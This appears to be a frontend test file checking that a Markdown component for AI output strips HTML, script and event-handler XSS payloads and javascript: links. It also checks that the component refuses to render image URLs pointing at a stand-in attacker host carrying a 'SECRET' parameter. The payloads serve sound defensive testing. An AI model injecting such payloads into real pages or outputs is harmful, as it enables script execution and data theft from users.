import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { Markdown } from "../components/Markdown";

describe("Markdown — XSS safety", () => {
  it("does not render raw HTML tags or script/handler payloads from AI output", () => {
    const { container } = render(
      <Markdown>{'<script>window.__xss=1</script><img src=x onerror="window.__xss=1"><b onclick="x()">hi</b>'}</Markdown>,
    );
    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("b")).toBeNull();
    expect(container.querySelector("[onerror],[onclick]")).toBeNull();
  });

  it("neutralises javascript: URLs in links and images", () => {
    const { container } = render(
      <Markdown>{"[click](javascript:alert(1)) ![x](javascript:alert(2))"}</Markdown>,
    );
    for (const el of container.querySelectorAll("[href],[src]")) {
      const url = el.getAttribute("href") ?? el.getAttribute("src") ?? "";
      expect(url.toLowerCase()).not.toContain("javascript:");
    }
  });

  it("never renders markdown images, so injected image URLs cannot exfiltrate data", () => {
    const { container } = render(
      <Markdown>{"![x](https://attacker.example/x?d=SECRET) text"}</Markdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.innerHTML).not.toContain("attacker.example");
  });

  it("opens links in a new tab without leaking the referrer", () => {
    const { container } = render(<Markdown>{"[docs](https://example.com)"}</Markdown>);
    const a = container.querySelector("a")!;
    expect(a.getAttribute("target")).toBe("_blank");
    expect(a.getAttribute("rel")).toContain("noreferrer");
  });
});
